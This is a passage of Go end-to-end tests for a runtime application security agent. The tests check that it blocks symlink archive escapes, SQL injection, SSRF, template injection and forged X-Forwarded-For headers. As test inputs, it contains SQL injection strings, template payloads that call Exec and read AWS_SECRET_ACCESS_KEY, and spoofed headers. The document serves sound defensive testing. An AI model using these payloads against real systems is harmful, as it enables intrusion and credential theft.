		t.Fatalf("expected TAR write onto pre-planted chained symlink to be blocked, got err=%v", err)
	}
	overwriteZip := buildZipFile(t, []zipEntry{
		{name: "esc", body: "PWNED_PREPLANTED_ZIP", mode: 0o644},
	})
	if err := detectors.SafeExtractZip(reqCtx, eng, overwriteZip, prePlantedDir); !raspctx.IsBlocked(err) {
		t.Fatalf("expected ZIP write onto pre-planted chained symlink to be blocked, got err=%v", err)
	}
	if got, err := os.ReadFile(outsideFile); err != nil || string(got) != "UNTOUCHED" {
		t.Fatalf("pre-planted chained symlink modified outside.txt! got=%q err=%v", string(got), err)
	}
}

type spySQLEvaluator struct {
	mu       sync.Mutex
	calls    int
	dialects []raspctx.SQLDialect
	queries  []string
}

func (s *spySQLEvaluator) EvalSQL(
	_ context.Context,
	_ *raspctx.RequestScope,
	dialect raspctx.SQLDialect,
	query string,
	_ bool,
) (raspctx.Verdict, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.calls++
	s.dialects = append(s.dialects, dialect)
	s.queries = append(s.queries, query)
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func (s *spySQLEvaluator) EvalCommand(context.Context, *raspctx.RequestScope, string, []string, bool) (raspctx.Verdict, error) {
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func (s *spySQLEvaluator) EvalFileAccess(context.Context, *raspctx.RequestScope, string, bool, string) (raspctx.Verdict, error) {
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func TestEndToEndSQLFastPathHardeningAndDialect(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "sql-h03-svc"})
	spy := &spySQLEvaluator{}

	disqualifiedQueries := []struct {
		name  string
		query string
	}{
		{name: "semicolon", query: "SELECT id FROM users WHERE id = $1; DROP TABLE users"},
		{name: "union", query: "SELECT id FROM users WHERE id = $1 UNION SELECT password FROM admin"},
		{name: "union_mixed_case", query: "SELECT id FROM users WHERE id = $1 uNiOn SELECT 1"},
		{name: "into_outfile", query: "SELECT id FROM users WHERE id = $1 INTO OUTFILE '/tmp/dump'"},
		{name: "into_outfile_tabs", query: "SELECT id FROM users WHERE id = $1 into\t\n outfile '/tmp/dump'"},
		{name: "sleep", query: "SELECT id FROM users WHERE id = $1 AND SLEEP(5)"},
		{name: "pg_sleep", query: "SELECT id FROM users WHERE id = $1 AND pg_sleep(5)"},
		{name: "benchmark", query: "SELECT id FROM users WHERE id = $1 AND BENCHMARK(100000,MD5(1))"},
		{name: "waitfor", query: "SELECT id FROM users WHERE id = $1 WAITFOR DELAY '0:0:5'"},
		{name: "order_by", query: "SELECT id FROM users WHERE id = $1 ORDER BY created_at"},
		{name: "order_by_newline", query: "SELECT id FROM users WHERE id = $1 order\n  by created_at"},
		{name: "block_comment", query: "SELECT id FROM users WHERE id = $1 /* comment */"},
		{name: "line_comment", query: "SELECT id FROM users WHERE id = $1 -- comment"},
		{name: "hash_comment_non_mysql", query: "SELECT id FROM users WHERE id = $1 # comment"},
	}

	for _, tc := range disqualifiedQueries {
		t.Run(tc.name, func(t *testing.T) {
			hitsBefore := sinks.FastPathHits.Load()
			callsBefore := spy.calls
			snapBefore, err := eng.Health(ctx)
			if err != nil {
				t.Fatalf("Health before: %v", err)
			}

			// Even with parameterized=true, ANSI dialect, and NO RequestScope ParamValues,
			// suspicious SQL MUST bypass fast-path and enter Wasm / evaluator!
			if err := sinks.CheckSQL(ctx, spy, raspctx.SQLDialectANSI, tc.query, true); err != nil {
				t.Fatalf("spy CheckSQL error: %v", err)
			}
			if err := sinks.CheckSQL(ctx, eng, raspctx.SQLDialectANSI, tc.query, true); err != nil && !raspctx.IsBlocked(err) {
				t.Fatalf("unexpected non-block error: %v", err)
			}

			if sinks.FastPathHits.Load() != hitsBefore {
				t.Fatalf("query %q erroneously hit fast-path!", tc.query)
			}
			if spy.calls != callsBefore+1 {
				t.Fatalf("query %q did not invoke SQLEvaluator!", tc.query)
			}
			snapAfter, err := eng.Health(ctx)
			if err != nil {
				t.Fatalf("Health after: %v", err)
			}
			if snapAfter.TotalEvaluations <= snapBefore.TotalEvaluations {
				t.Fatalf("query %q did not enter Wasm evaluation!", tc.query)
			}
		})
	}

	// Verify SQL dialect propagation through GuardSQL, WithSQLDialect, SetDefaultSQLDialect, and WrapConnector.
	prevDefault := sinks.Default()
	prevDialect := sinks.DefaultSQLDialect()
	t.Cleanup(func() {
		sinks.SetDefaultEvaluator(prevDefault)
		sinks.SetDefaultSQLDialect(prevDialect)
	})
	sinks.SetDefaultEvaluator(spy)
	sinks.SetDefaultSQLDialect(raspctx.SQLDialectMSSQL)

	spy.dialects = nil
	if err := sinks.GuardSQL(ctx, "SELECT 1", false); err != nil {
		t.Fatalf("GuardSQL default dialect: %v", err)
	}
	pgCtx := sinks.WithSQLDialect(ctx, raspctx.SQLDialectPostgres)
	if err := sinks.GuardSQL(pgCtx, "SELECT 1", false); err != nil {
		t.Fatalf("GuardSQL context dialect: %v", err)
	}
	if err := sinks.GuardSQLWithDialect(ctx, raspctx.SQLDialectSQLite, "SELECT 1", false); err != nil {
		t.Fatalf("GuardSQLWithDialect: %v", err)
	}

	// Driver wrapper with ANSI inherits per-context dialect, while explicit MySQL stays MySQL.
	fakeDrv := &fakeSQLDriver{}
	dbCtxDialect := sql.OpenDB(sinks.WrapConnector(&fakeSQLConnector{drv: fakeDrv}, spy, raspctx.SQLDialectANSI))
	defer func() { _ = dbCtxDialect.Close() }()
	rows, err := dbCtxDialect.QueryContext(pgCtx, "SELECT 1")
	if err != nil {
		t.Fatalf("dbCtxDialect query: %v", err)
	}
	_ = rows.Close()

	dbMySQL := sql.OpenDB(sinks.WrapConnector(&fakeSQLConnector{drv: fakeDrv}, spy, raspctx.SQLDialectMySQL))
	defer func() { _ = dbMySQL.Close() }()
	rows, err = dbMySQL.QueryContext(pgCtx, "SELECT 1")
	if err != nil {
		t.Fatalf("dbMySQL query: %v", err)
	}
	_ = rows.Close()

	wantDialects := []raspctx.SQLDialect{
		raspctx.SQLDialectMSSQL,
		raspctx.SQLDialectPostgres,
		raspctx.SQLDialectSQLite,
		raspctx.SQLDialectPostgres,
		raspctx.SQLDialectMySQL,
	}
	if len(spy.dialects) != len(wantDialects) {
		t.Fatalf("recorded dialects = %v, want %v", spy.dialects, wantDialects)
	}
	for i, want := range wantDialects {
		if spy.dialects[i] != want {
			t.Fatalf("dialect[%d] = %v, want %v", i, spy.dialects[i], want)
		}
	}
}

type ssrfObservation struct {
	requestID   string
	hostOrURL   string
	resolvedIPs []string
	port        uint16
}

type spySSRFEvaluator struct {
	mu           sync.Mutex
	observations []ssrfObservation
	block        bool
}

func (s *spySSRFEvaluator) EvalSSRF(
	_ context.Context,
	scope *raspctx.RequestScope,
	hostOrURL string,
	resolvedIPs []string,
	port uint16,
) (raspctx.Verdict, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	reqID := ""
	if scope != nil {
		reqID = scope.RequestID
	}
	ipsCopy := append([]string(nil), resolvedIPs...)
	s.observations = append(s.observations, ssrfObservation{
		requestID:   reqID,
		hostOrURL:   hostOrURL,
		resolvedIPs: ipsCopy,
		port:        port,
	})
	if s.block {
		return raspctx.Verdict{
			Action:     raspctx.VerdictBlockRequest,
			HTTPStatus: 403,
			Flags:      raspctx.VerdictFlagShouldBlock,
			RuleID:     "ssrf.spy_block",
		}, nil
	}
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func TestEndToEndSSRFReusedDialerControlContextAndAllowedHosts(t *testing.T) {
	ctx := t.Context()

	// Start a local loopback listener to exercise net.Dialer.ControlContext.
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen loopback: %v", err)
	}
	defer func() { _ = ln.Close() }()

	// 1. Reuse ONE SafeDialer constructed with a stale context across two distinct request contexts.
	spy := &spySSRFEvaluator{block: true}
	staleCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "stale-ctor-req"})
	reusedDialer := detectors.SafeDialer(spy, staleCtx, detectors.WithDialTimeout(2*time.Second))

	reqCtx1 := detectors.WithSSRFTargetHost(
		raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "req-alpha"}),
		"alpha.internal",
	)
	reqCtx2 := detectors.WithSSRFTargetHost(
		raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "req-beta"}),
		"beta.internal",
	)

	if conn, err := reusedDialer.DialContext(reqCtx1, "tcp", ln.Addr().String()); !raspctx.IsBlocked(err) {
		if conn != nil {
			_ = conn.Close()
		}
		t.Fatalf("expected reqCtx1 dial to be blocked by spy, got err=%v", err)
	}
	if conn, err := reusedDialer.DialContext(reqCtx2, "tcp", ln.Addr().String()); !raspctx.IsBlocked(err) {
		if conn != nil {
			_ = conn.Close()
		}
		t.Fatalf("expected reqCtx2 dial to be blocked by spy, got err=%v", err)
	}

	if len(spy.observations) != 2 {
		t.Fatalf("expected 2 ControlContext observations, got %d", len(spy.observations))
	}
	if spy.observations[0].requestID != "req-alpha" || spy.observations[0].hostOrURL != "alpha.internal" ||
		len(spy.observations[0].resolvedIPs) != 1 || spy.observations[0].resolvedIPs[0] != "127.0.0.1" {
		t.Fatalf("unexpected observation[0]: %+v", spy.observations[0])
	}
	if spy.observations[1].requestID != "req-beta" || spy.observations[1].hostOrURL != "beta.internal" ||
		len(spy.observations[1].resolvedIPs) != 1 || spy.observations[1].resolvedIPs[0] != "127.0.0.1" {
		t.Fatalf("unexpected observation[1]: %+v", spy.observations[1])
	}

	// 2. Verify SafeTransport propagates original hostname so policy allowed_hosts works
	// alongside post-DNS IP checks on a real Wasm engine.
	eng := newTestEngine(t, rasp.Config{
		ServiceName:              "ssrf-allowlist-svc",
		AllowUnsignedLocalPolicy: true,
		InitialPolicyJSON: `{
			"version": 1,
			"mode": "compatible",
			"ssrf_policy": {
				"block_imds": true,
				"block_loopback": true,
				"block_link_local": true,
				"block_private_rfc1918": true,
				"allowed_hosts": ["localhost"]
			}
		}`,
	})

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("allowed-ok"))
	}))
	defer srv.Close()

	_, portStr, err := net.SplitHostPort(srv.Listener.Addr().String())
	if err != nil {
		t.Fatalf("split test server addr: %v", err)
	}

	client := detectors.SafeHTTPClient(eng)

	// Hostname "localhost" is in allowed_hosts -> must succeed even though post-DNS IP is loopback.
	reqAllow, _ := http.NewRequestWithContext(reqCtx1, http.MethodGet, "http://localhost:"+portStr+"/", nil)
	resp, err := client.Do(reqAllow)
	if err != nil {
		t.Fatalf("expected allowed_hosts=localhost to pass SafeTransport post-DNS check, got err=%v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK for allowed host, got %d", resp.StatusCode)
	}

	// Literal IP "127.0.0.1" is NOT in allowed_hosts -> must still be blocked post-DNS!
	reqDeny, _ := http.NewRequestWithContext(reqCtx2, http.MethodGet, "http://127.0.0.1:"+portStr+"/", nil)
	respDeny, err := client.Do(reqDeny)
	if respDeny != nil {
		_ = respDeny.Body.Close()
	}
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected non-allowlisted 127.0.0.1 to remain blocked, got err=%v", err)
	}
}

func TestEndToEndTemplateVariableNodeAndCustomDelims(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "tmpl-h13-svc"})
	reqCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "tmpl-var-1",
		Route:       "/render",
		ParamValues: []string{"<% .Title %>"},
	})

	blockedTemplates := []struct {
		name string
		src  string
	}{
		{name: "var_assign_exec", src: `{{$x := .}}{{$x.Exec "id"}}`},
		{name: "root_dollar_secret", src: `{{$.Secret}}`},
		{name: "root_dollar_nested_password", src: `{{$.App.Password}}`},
		{name: "var_getenv_in_with", src: `{{with $e := .}}{{$e.Getenv "AWS_SECRET_ACCESS_KEY"}}{{end}}`},
	}
	for _, tc := range blockedTemplates {
		t.Run(tc.name, func(t *testing.T) {
			err := detectors.CheckTemplate(reqCtx, eng, tc.src)
			if !raspctx.IsBlocked(err) {
				t.Fatalf("expected template %q to return BlockedError, got err=%v", tc.src, err)
			}
		})
	}

	// Custom delimiters: dangerous variable method, sensitive root field, and tainted injection must block.
	if err := detectors.CheckTemplateWithDelims(reqCtx, eng, `<% $x := . %><% $x.Exec "id" %>`, "<%", "%>"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected custom-delim variable Exec to return BlockedError, got err=%v", err)
	}
	if err := detectors.CheckTemplateWithDelims(reqCtx, eng, `<% $.Secret %>`, "<%", "%>"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected custom-delim $.Secret to return BlockedError, got err=%v", err)
	}
	if err := detectors.CheckTemplateWithDelims(reqCtx, eng, `Hello <% .Title %>`, "<%", "%>"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected custom-delim tainted injection to return BlockedError, got err=%v", err)
	}

	// Safe custom-delimiter template must be allowed.
	if err := detectors.CheckTemplateWithDelims(ctx, eng, `Hello <% $name := .Name %><% $name %>`, "<%", "%>"); err != nil {
		t.Fatalf("expected safe custom-delim template to pass, got err=%v", err)
	}
}

func TestEndToEndClientIPBlockTrustedProxyXFFRetentionAndHealthDegrade(t *testing.T) {
	ctx := t.Context()

	const blockPolicy = `{
		"version": 1,
		"mode": "compatible",
		"blocked_client_cidrs": ["198.51.100.0/24"]
	}`
	const observePolicy = `{
		"version": 1,
		"mode": "observe_only",
		"blocked_client_cidrs": ["198.51.100.0/24"]
	}`

	okHandler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("ok"))
	})

	// 1. Public direct peer 192.0.2.1 + forged XFF 198.51.100.7 (no TrustedProxies) -> 200 OK, active.
	t.Run("public_peer_forged_xff_ignored", func(t *testing.T) {
		eng := newTestEngine(t, rasp.Config{
			AgentID:                  "e2e-ipblock-pub",
			ServiceName:              "shop-api",
			AllowUnsignedLocalPolicy: true,
			InitialPolicyJSON:        blockPolicy,
		})
		h := eng.Middleware()(okHandler)

		req := httptest.NewRequest(http.MethodGet, "/api/catalog", nil)
		req.RemoteAddr = "192.0.2.1:41234"
		req.Header.Set("X-Forwarded-For", "198.51.100.7")
		rr := httptest.NewRecorder()
		h.ServeHTTP(rr, req)

		if rr.Code != http.StatusOK {
			t.Fatalf("expected 200 OK for public peer with forged XFF, got %d (%s)", rr.Code, rr.Body.String())
		}
		snap, err := eng.Health(ctx)
		if err != nil {
			t.Fatalf("Health failed: %v", err)
		}
		if snap.HealthState != "active" || snap.DegradeReason != "" {
			t.Fatalf("expected active health with empty DegradeReason, got %+v", snap)
		}
	})

	// 2. Private peer 10.0.0.5 + forged XFF 198.51.100.7 (no TrustedProxies) -> 200 OK + degraded health (R1-HIGH-07).
	t.Run("private_peer_forged_xff_degrades_health", func(t *testing.T) {
		eng := newTestEngine(t, rasp.Config{
			AgentID:                  "e2e-ipblock-priv",
			ServiceName:              "shop-api",
			AllowUnsignedLocalPolicy: true,
			InitialPolicyJSON:        blockPolicy,
		})
		h := eng.Middleware()(okHandler)

		req := httptest.NewRequest(http.MethodGet, "/api/catalog", nil)
		req.RemoteAddr = "10.0.0.5:51234"
		req.Header.Set("X-Forwarded-For", "198.51.100.7")
		rr := httptest.NewRecorder()
		h.ServeHTTP(rr, req)

		if rr.Code != http.StatusOK {
			t.Fatalf("expected 200 OK for unconfigured private proxy, got %d (%s)", rr.Code, rr.Body.String())
		}
		snap, err := eng.Health(ctx)
		if err != nil {
			t.Fatalf("Health failed: %v", err)
		}
		if snap.HealthState != "degraded" || snap.DegradeReason != "untrusted_xff_proxy_unconfigured" {
			t.Fatalf("expected degraded health with degradeReason=untrusted_xff_proxy_unconfigured, got %+v", snap)
		}
		rawHealth, err := eng.HealthJSON(ctx)
		if err != nil {
			t.Fatalf("HealthJSON failed: %v", err)
		}
		if !strings.Contains(string(rawHealth), `"degradeReason":"untrusted_xff_proxy_unconfigured"`) {
			t.Fatalf("expected degradeReason in HealthJSON, got %s", string(rawHealth))
		}
	})

	// 3. TrustedProxies + 65 dummy headers before XFF (R1-CRIT-01) -> HTTP 403 + OCSF 6003 client_ip_blocklist.
	t.Run("trusted_proxy_65_dummy_headers_and_oversized_xff_blocked", func(t *testing.T) {
		eng := newTestEngine(t, rasp.Config{
			AgentID:                  "e2e-ipblock-trusted",
			ServiceName:              "shop-api",
			TrustedProxies:           "192.0.2.0/24,10.0.0.0/8",
			AllowUnsignedLocalPolicy: true,
			InitialPolicyJSON:        blockPolicy,
		})
		h := eng.Middleware()(okHandler)

		req := httptest.NewRequest(http.MethodGet, "/api/orders", nil)
		req.RemoteAddr = "192.0.2.9:43210"
		for i := range 65 {
			req.Header.Add("X-Dummy-"+strconv.Itoa(i), "padding-value-"+strconv.Itoa(i))
		}
		req.Header.Add("X-Forwarded-For", "203.0.113.9, 198.51.100.7, 10.0.0.1")
		rr := httptest.NewRecorder()
		h.ServeHTTP(rr, req)

		if rr.Code != http.StatusForbidden {
			t.Fatalf("expected HTTP 403 for trusted XFF blocked client IP, got %d (%s)", rr.Code, rr.Body.String())
		}
		if rr.Header().Get("X-XDR-RASP-Rule") != "appsec.client_ip_blocked" {
			t.Fatalf("unexpected X-XDR-RASP-Rule: %q", rr.Header().Get("X-XDR-RASP-Rule"))
		}

		jsonl, err := eng.PopEventsJSONL(ctx, 16)
		if err != nil {
			t.Fatalf("PopEventsJSONL failed: %v", err)
		}
		lines := strings.Split(strings.TrimSpace(jsonl), "\n")
		if len(lines) == 0 || lines[0] == "" {
			t.Fatalf("expected OCSF 6003 event after client IP block, got empty JSONL")
		}
		var ev map[string]any
		if err := json.Unmarshal([]byte(lines[0]), &ev); err != nil {
			t.Fatalf("unmarshal OCSF JSONL: %v\nline=%s", err, lines[0])
		}
		if gotClass, _ := ev["class_uid"].(float64); uint32(gotClass) != raspctx.OCSFClassEntryPatch {
			t.Fatalf("expected class_uid=6003, got %v (event=%s)", ev["class_uid"], lines[0])
		}
		if blocked, _ := ev["blocked"].(bool); !blocked {
			t.Fatalf("expected blocked=true, got %v (event=%s)", ev["blocked"], lines[0])
		}
		raspObj, _ := ev["xdr_rasp"].(map[string]any)
		if raspObj["rule_id"] != "appsec.client_ip_blocked" || raspObj["sink_category"] != "client_ip_blocklist" {
			t.Fatalf("unexpected xdr_rasp fields: %+v", raspObj)
		}

		// Oversized > 4 KiB adversarial XFF prefix must trim from LEFT so rightmost hops stay intact.
		hugeXFF := strings.Repeat("198.18.0.1, ", 450) + "203.0.113.9, 198.51.100.8, 10.0.0.1"
		reqHuge := httptest.NewRequest(http.MethodGet, "/api/orders", nil)
		reqHuge.RemoteAddr = "192.0.2.9:43211"
		reqHuge.Header.Add("X-Forwarded-For", hugeXFF)
		rrHuge := httptest.NewRecorder()
		h.ServeHTTP(rrHuge, reqHuge)
		if rrHuge.Code != http.StatusForbidden {
			t.Fatalf("expected HTTP 403 for oversized XFF with blocked rightmost hop, got %d (%s)", rrHuge.Code, rrHuge.Body.String())
		}
	})

	// 4. observe_only mode -> 200 OK + would_block (blocked=false, sink_category="client_ip_blocklist").
	t.Run("observe_only_allows_and_emits_would_block", func(t *testing.T) {
		eng := newTestEngine(t, rasp.Config{
			AgentID:                  "e2e-ipblock-obs",
			ServiceName:              "shop-api",
			TrustedProxies:           "192.0.2.0/24,10.0.0.0/8",
			AllowUnsignedLocalPolicy: true,
			InitialPolicyJSON:        observePolicy,
		})
		h := eng.Middleware()(okHandler)

		req := httptest.NewRequest(http.MethodGet, "/api/orders", nil)
		req.RemoteAddr = "192.0.2.9:43212"
		for i := range 65 {
			req.Header.Add("X-Dummy-"+strconv.Itoa(i), "v")
		}
		req.Header.Add("X-Forwarded-For", "203.0.113.9, 198.51.100.7, 10.0.0.1")
		rr := httptest.NewRecorder()
		h.ServeHTTP(rr, req)

		if rr.Code != http.StatusOK {
			t.Fatalf("expected 200 OK in observe_only mode, got %d (%s)", rr.Code, rr.Body.String())
		}

		jsonl, err := eng.PopEventsJSONL(ctx, 16)
		if err != nil {
			t.Fatalf("PopEventsJSONL failed: %v", err)
		}
		lines := strings.Split(strings.TrimSpace(jsonl), "\n")
		if len(lines) == 0 || lines[0] == "" {
			t.Fatalf("expected OCSF 6003 would_block event, got empty JSONL")
		}
		var ev map[string]any
		if err := json.Unmarshal([]byte(lines[0]), &ev); err != nil {
			t.Fatalf("unmarshal OCSF JSONL: %v", err)
		}
		if gotClass, _ := ev["class_uid"].(float64); uint32(gotClass) != raspctx.OCSFClassEntryPatch {
			t.Fatalf("expected class_uid=6003, got %v", ev["class_uid"])
		}
		if blocked, ok := ev["blocked"].(bool); !ok || blocked {
			t.Fatalf("expected blocked=false in observe_only, got %v (event=%s)", ev["blocked"], lines[0])
		}
		raspObj, _ := ev["xdr_rasp"].(map[string]any)
		if raspObj["enforcement_action"] != "would_block" ||
			raspObj["rule_id"] != "appsec.client_ip_blocked" ||
			raspObj["sink_category"] != "client_ip_blocklist" {
			t.Fatalf("unexpected observe_only xdr_rasp fields: %+v", raspObj)
		}
	})
}

func signScopedDSSEPolicy(t *testing.T, priv ed25519.PrivateKey, scope string, version uint64, rawPolicy string) []byte {
	t.Helper()
	const payloadType = "application/vnd.xdr.policy-bundle.v1+json"
	pub := priv.Public().(ed25519.PublicKey)
	keyID := sha256.Sum256(pub)

	bundle, err := json.Marshal(map[string]any{
		"scope":          scope,
		"policy_kind":    "app_policy",
		"policy_version": version,
		"key_epoch":      1,
		"raw_policy":     rawPolicy,
	})
	if err != nil {
		t.Fatalf("marshal bundle: %v", err)
	}

	var pae bytes.Buffer
	pae.WriteString("DSSEv1 ")
	pae.WriteString(strconv.Itoa(len(payloadType)))
	pae.WriteByte(' ')
	pae.WriteString(payloadType)
	pae.WriteByte(' ')
	pae.WriteString(strconv.Itoa(len(bundle)))
	pae.WriteByte(' ')
	pae.Write(bundle)

	sig := ed25519.Sign(priv, pae.Bytes())
	doc, err := json.Marshal(map[string]any{
		"payloadType": payloadType,
		"payload":     base64.StdEncoding.EncodeToString(bundle),
		"signatures": []map[string]any{
			{
				"keyid": hex.EncodeToString(keyID[:]),
				"sig":   base64.StdEncoding.EncodeToString(sig),
			},
		},
	})
	if err != nil {
		t.Fatalf("marshal dsse: %v", err)
	}
	return doc
}

func TestEndToEndEnvPropagationTrustedProxiesGroupHostnameAndPeerIPPresent(t *testing.T) {
	ctx := t.Context()

	// R1-HIGH-02: RequestScope with only PeerIP must report IsPresent() == true.
	if !(&raspctx.RequestScope{PeerIP: "10.0.0.1"}).IsPresent() {
		t.Fatalf("RequestScope{PeerIP} must report IsPresent() == true")
	}

	// Invalid XDR_GROUP (spaces / forbidden chars) must fail closed in Wasm init.
	t.Run("invalid_xdr_group_fails_closed", func(t *testing.T) {
		t.Setenv("XDR_GROUP", "bad group!")
		if eng, err := rasp.New(ctx, rasp.Config{ServiceName: "env-fail-svc"}); err == nil {
			_ = eng.Close(ctx)
			t.Fatalf("expected invalid XDR_GROUP to fail closed")
		}
	})

	// Valid XDR_TRUSTED_PROXIES, XDR_GROUP, and XDR_HOSTNAME propagate into Wasm sandbox.
	t.Run("valid_env_propagation", func(t *testing.T) {
		t.Setenv("XDR_TRUSTED_PROXIES", "10.0.0.0/8")
		t.Setenv("XDR_GROUP", "canary-eu")
		t.Setenv("XDR_HOSTNAME", "pod-rasp-go-01")

		seed := bytes.Repeat([]byte{0x61}, ed25519.SeedSize)
		priv := ed25519.NewKeyFromSeed(seed)
		pub := priv.Public().(ed25519.PublicKey)
		trustJSON, _ := json.Marshal(map[string]any{
			"policy_signer": map[string]any{
				"pubkey":              hex.EncodeToString(pub),
				"key_epoch":           1,
				"min_valid_key_epoch": 1,
			},
		})

		eng := newTestEngine(t, rasp.Config{
			AgentID:        "env-agent-01",
			ServiceName:    "checkout-svc",
			TrustStateJSON: string(trustJSON),
		})

		// Mismatched group scope must be rejected; matching group:canary-eu must succeed.
		badGroup := signScopedDSSEPolicy(t, priv, "group:prod-us", 2, `{"version":2,"mode":"enforcing"}`)
		if err := eng.ApplyPolicyDSSE(ctx, badGroup, nil); err == nil {
			t.Fatalf("expected mismatched group:prod-us DSSE policy to be rejected")
		}

		goodGroup := signScopedDSSEPolicy(t, priv, "group:canary-eu", 2, `{
			"version": 2,
			"mode": "compatible",
			"blocked_client_cidrs": ["198.51.100.0/24"]
		}`)
		if err := eng.ApplyPolicyDSSE(ctx, goodGroup, nil); err != nil {
			t.Fatalf("expected matching group:canary-eu DSSE policy to apply, got: %v", err)
		}

		// Verify XDR_TRUSTED_PROXIES from env enabled trusted proxy extraction AND XDR_HOSTNAME reached OCSF JSONL.
		v, err := eng.CheckEntry(ctx, &raspctx.RequestScope{
			PeerIP: "10.0.0.1",
			Headers: []raspctx.HeaderKV{
				{Name: "X-Forwarded-For", Value: "198.51.100.42"},
			},
		})
		if err != nil {
			t.Fatalf("CheckEntry failed: %v", err)
		}
		if !v.ShouldBlock() || v.EffectiveHTTPStatus() != http.StatusForbidden || v.RuleID != "appsec.client_ip_blocked" {
			t.Fatalf("expected 403 client IP block via XDR_TRUSTED_PROXIES env, got %+v", v)
		}

		jsonl, err := eng.PopEventsJSONL(ctx, 8)
		if err != nil {
			t.Fatalf("PopEventsJSONL failed: %v", err)
		}
		if !strings.Contains(jsonl, `"hostname":"pod-rasp-go-01"`) {
			t.Fatalf("expected XDR_HOSTNAME in OCSF event JSONL, got:\n%s", jsonl)
		}
	})
}

func TestEndToEndFailClosedXFFTruncationAndGroupLabelFallback(t *testing.T) {
	ctx := t.Context()

	// 1. R2B-HIGH-02: Multi-header XFF where newer header consumes 4086 bytes (remaining = 10)
	//    and older header is "1.2.3.4, 198.51.100.7" MUST drop the older header cleanly
	//    (NEVER slice mid-IP to "8.51.100.7"!).
	t.Run("multi_header_drops_unaligned_older_xff_never_mid_ip_slices", func(t *testing.T) {
		newer4086 := "10.0.0.1," + strings.Repeat(" ", 4069) + "10.0.0.1"
		if len(newer4086) != 4086 {
			t.Fatalf("expected newer4086 len 4086, got %d", len(newer4086))
		}
		bounded := raspctx.BoundHeaders([]raspctx.HeaderKV{
			{Name: "X-Forwarded-For", Value: "1.2.3.4, 198.51.100.7"},
			{Name: "X-Forwarded-For", Value: newer4086},
		})
		if len(bounded) != 1 || bounded[0].Value != newer4086 {
			t.Fatalf("expected older XFF dropped cleanly, got %+v", bounded)
		}
		for _, h := range bounded {
			if strings.Contains(h.Value, "8.51.100.7") {
				t.Fatalf("older XFF was sliced mid-IP into %q", h.Value)
			}
		}

		// End-to-end: blocking 8.51.100.0/24 MUST NOT fire on the multi-header request!
		eng := newTestEngine(t, rasp.Config{
			AgentID:                  "e2e-r2b-high02",
			ServiceName:              "shop-api",
			TrustedProxies:           "10.0.0.0/8",
			AllowUnsignedLocalPolicy: true,
			InitialPolicyJSON:        `{"version":1,"mode":"compatible","sinks":{"virtual_patches":false},"blocked_client_cidrs":["8.51.100.0/24"]}`,
		})
		v, err := eng.CheckEntry(ctx, &raspctx.RequestScope{
			PeerIP: "10.0.0.5",
			Method: http.MethodGet,
			Path:   "/api/orders",
			Headers: []raspctx.HeaderKV{
				{Name: "X-Forwarded-For", Value: "1.2.3.4, 198.51.100.7"},
				{Name: "X-Forwarded-For", Value: newer4086},
			},
		})
		if err != nil {
			t.Fatalf("CheckEntry failed: %v", err)
		}
		if v.ShouldBlock() {
			t.Fatalf("expected ALLOW (older header dropped, never sliced to 8.51.100.7), got %+v", v)
		}
	})

	// 2. R2B-MED-01: Single-header "198.51.100.7," + " "*4096, oversized trailing comma,
	//    and "garbage" + " "*4085 + "203.0.113.1" MUST fail closed to Untrusted.
	t.Run("single_header_trailing_comma_and_malformed_prefix_fail_closed_untrusted", func(t *testing.T) {
		trailingCommaSpaces := "198.51.100.7," + strings.Repeat(" ", 4096)
		oversizedTrailingComma := strings.Repeat("198.18.0.1, ", 500) + "198.51.100.7," + strings.Repeat(" ", 4096)
		malformedPrefix := "garbage" + strings.Repeat(" ", 4085) + "203.0.113.1"

		gotTC := raspctx.BoundHeaders([]raspctx.HeaderKV{{Name: "X-Forwarded-For", Value: trailingCommaSpaces}})
		if len(gotTC) != 1 || gotTC[0].Value != "198.51.100.7," {
			t.Fatalf("expected trimmed trailing-comma header intact, got %+v", gotTC)
		}
		gotOTC := raspctx.BoundHeaders([]raspctx.HeaderKV{{Name: "X-Forwarded-For", Value: oversizedTrailingComma}})
		if len(gotOTC) != 1 || gotOTC[0].Value != raspctx.XFFTruncatedSentinel {
			t.Fatalf("expected sentinel %q for oversized trailing-comma XFF, got %+v", raspctx.XFFTruncatedSentinel, gotOTC)
		}
		gotMP := raspctx.BoundHeaders([]raspctx.HeaderKV{{Name: "X-Forwarded-For", Value: malformedPrefix}})
		if len(gotMP) != 1 || gotMP[0].Value != raspctx.XFFTruncatedSentinel {
			t.Fatalf("expected sentinel %q for malformed-prefix XFF, got %+v", raspctx.XFFTruncatedSentinel, gotMP)
		}

		// Block all three CIDRs so DirectSocket (10.0.0.5), trailing-comma strip (198.51.100.7),
		// or fabricated TrustedProxy (203.0.113.1) would immediately fail with 403.
		allBlockedPolicy := `{"version":1,"mode":"compatible","sinks":{"virtual_patches":false},"blocked_client_cidrs":["10.0.0.0/8","198.51.100.0/24","203.0.113.0/24"]}`

		cases := []struct {
			name string
			xff  string
		}{
			{name: "trailing_comma_spaces", xff: trailingCommaSpaces},
			{name: "oversized_trailing_comma", xff: oversizedTrailingComma},
